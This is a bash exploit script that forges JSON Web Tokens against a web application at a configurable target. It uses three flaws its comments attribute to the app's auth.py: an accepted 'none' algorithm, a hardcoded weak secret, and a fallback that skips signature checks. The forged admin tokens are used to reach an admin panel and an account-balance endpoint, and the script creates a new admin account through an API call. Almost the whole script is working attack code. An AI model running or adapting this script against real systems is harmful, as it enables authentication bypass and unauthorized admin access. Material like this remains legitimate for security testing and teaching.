#!/usr/bin/env bash
# JWT forgery via three distinct paths confirmed directly in source (auth.py):
# (1) ALGORITHMS = ['HS256', 'none'] -- the server accepts a completely unsigned
#     "alg: none" token outright; (2) JWT_SECRET = "secret123" is hardcoded and
#     guessable, allowing full HS256 forgery; (3) a fallback path decodes with
#     verify_signature=False whenever normal verification raises
#     InvalidSignatureError, accepting a badly-signed token anyway.
TARGET=${1:-192.0.2.141}

echo "[JWT-AlgorithmConfusion] Forging alg=none unsigned admin token..."
NONE_TOKEN=$(python3 -c "
import jwt, datetime
payload = {'user_id': 1, 'username': 'forged_none_admin', 'is_admin': True, 'iat': datetime.datetime.utcnow().timestamp()}
print(jwt.encode(payload, key='', algorithm='none'))
")
curl -s --max-time 10 "http://$TARGET:8083/sup3r_s3cr3t_admin" \
  -H "Authorization: Bearer $NONE_TOKEN" -o /dev/null -w "alg=none -> admin panel: %{http_code}\n"
curl -s --max-time 10 "http://$TARGET:8083/check_balance/0000000001" \
  -H "Authorization: Bearer $NONE_TOKEN" -o /dev/null -w "alg=none -> check_balance: %{http_code}\n"

echo "[JWT-AlgorithmConfusion] Forging HS256 admin token with the known weak secret..."
HS256_TOKEN=$(python3 -c "
import jwt, datetime
payload = {'user_id': 1, 'username': 'forged_hs256_admin', 'is_admin': True, 'iat': datetime.datetime.utcnow().timestamp()}
print(jwt.encode(payload, key='secret123', algorithm='HS256'))
")
curl -s --max-time 10 "http://$TARGET:8083/sup3r_s3cr3t_admin" \
  -H "Authorization: Bearer $HS256_TOKEN" -o /dev/null -w "hs256-weak-secret -> admin panel: %{http_code}\n"
curl -s --max-time 10 -X POST "http://$TARGET:8083/admin/create_admin" \
  -H "Authorization: Bearer $HS256_TOKEN" -H "Content-Type: application/json" \
  -d "{\"username\":\"forged_probe_$RANDOM\",\"password\":\"Probe#12345\"}" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2

echo "[JWT-AlgorithmConfusion] Sending a badly-signed token to trigger the verify_signature=False fallback..."
BAD_SIG_TOKEN=$(python3 -c "
import jwt, datetime
payload = {'user_id': 1, 'username': 'forged_badsig_admin', 'is_admin': True, 'iat': datetime.datetime.utcnow().timestamp()}
print(jwt.encode(payload, key='completely_wrong_secret_xyz', algorithm='HS256'))
")
curl -s --max-time 10 "http://$TARGET:8083/sup3r_s3cr3t_admin" \
  -H "Authorization: Bearer $BAD_SIG_TOKEN" -o /dev/null -w "bad-signature-fallback -> admin panel: %{http_code}\n"
